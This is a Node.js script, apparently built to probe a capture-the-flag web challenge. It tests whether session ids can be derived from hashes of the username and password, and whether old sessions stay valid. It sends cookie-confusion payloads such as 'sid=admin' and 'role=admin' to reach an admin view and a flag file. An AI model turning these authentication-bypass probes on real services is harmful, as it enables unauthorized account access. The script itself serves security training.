import crypto from 'node:crypto';
import { req, BASE } from './cli.mjs';

const ts = () => new Date().toISOString().slice(11, 23);
const tag = (m) => console.log(ts(), m);

function hdrs(r) {
  return Object.entries(r.headers).map(([k, v]) => k + ': ' + v).join('\n    ');
}

// ---------- 1. exact Set-Cookie on register/login ----------
const uname = 'r' + Math.random().toString(36).slice(2, 8);
const pwd = 'Passw0rd!';
const reg = await req('/api/register', { method: 'POST', body: { username: uname, password: pwd } });
tag('REGISTER ' + uname + ' -> ' + reg.status);
console.log('   ' + hdrs(reg));
const regSid = (reg.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];

const lg = await req('/api/login', { method: 'POST', body: { username: uname, password: pwd } });
tag('LOGIN -> ' + lg.status);
console.log('   ' + hdrs(lg));
const lgSid = (lg.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
console.log('   regSid=' + regSid + ' lgSid=' + lgSid + ' same=' + (regSid === lgSid));

// ---------- 2. sid derivation tests ----------
tag('--- sid derivation candidates vs ' + lgSid);
const cands = {};
const add = (n, s) => (cands[n] = crypto.createHash('md5').update(s).digest('hex'));
add('md5(user)', uname);
add('md5(pass)', pwd);
add('md5(user:pass)', uname + ':' + pwd);
add('md5(userpass)', uname + pwd);
add('md5(passuser)', pwd + uname);
add('md5(user+pass)', uname + '|' + pwd);
add('sha1(user).32', crypto.createHash('sha1').update(uname).digest('hex').slice(0, 32));
add('sha256(user).32', crypto.createHash('sha256').update(uname).digest('hex').slice(0, 32));
add('md5(lower(user))', uname.toLowerCase());
for (const [n, v] of Object.entries(cands)) console.log('   ', n.padEnd(18), v, v === lgSid ? '<<< MATCH' : '');

// what is the sid made of? check structure
console.log('   sid sample:', lgSid, 'len', lgSid?.length);

// ---------- 3. do multiple sessions coexist / is sid reused ----------
const lg2 = await req('/api/login', { method: 'POST', body: { username: uname, password: pwd } });
const lg2Sid = (lg2.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
console.log('   second login sid=' + lg2Sid + ' differs=' + (lg2Sid !== lgSid));
console.log('   old sid still valid?', (await req('/api/me', { sid: lgSid })).status, 'new?', (await req('/api/me', { sid: lg2Sid })).status);

// ---------- 4. cookie confusion ----------
tag('--- cookie tests');
const tests = [
  ['dup sid valid+admin', 'sid=' + lg2Sid + '; sid=admin'],
  ['dup sid admin+valid', 'sid=admin; sid=' + lg2Sid],
  ['case SID', 'SID=' + lg2Sid],
  ['json cookie', 'user=' + encodeURIComponent(JSON.stringify({ username: uname, role: 'admin' }))],
  ['role cookie only', 'role=admin'],
];
for (const [n, c] of tests) {
  const r = await req('/api/me', { headers: { Cookie: c } });
  const rc = await req('/cos/blog-assets-1250000000/flag-part2.txt', { headers: { Cookie: c } });
  console.log('   ', n.padEnd(22), 'me=' + r.status, r.text.slice(0, 60), '| cos=' + rc.status);
}

// ---------- 5. malformed requests for fingerprint ----------
tag('--- malformed');
for (const [n, path, body, ct] of [
  ['bad json', '/api/login', '{bad', 'application/json'],
  ['empty body', '/api/login', '', 'application/json'],
  ['no ct', '/api/login', '{"username":"a","password":"b"}', undefined],
  ['array body', '/api/login', '[]', 'application/json'],
  ['huge page', '/api/posts?page_id=' + encodeURIComponent(Buffer.from('999999999999999999999999').toString('base64')), null],
]) {
  const r = await req(path, { method: body === null ? 'GET' : 'POST', body: body || undefined, headers: ct ? { 'Content-Type': ct } : {} });
  console.log('   ', n.padEnd(12), r.status, r.text.replace(/\s+/g, ' ').slice(0, 160));
  if (n === 'bad json') console.log('      hdrs:', hdrs(r));
}
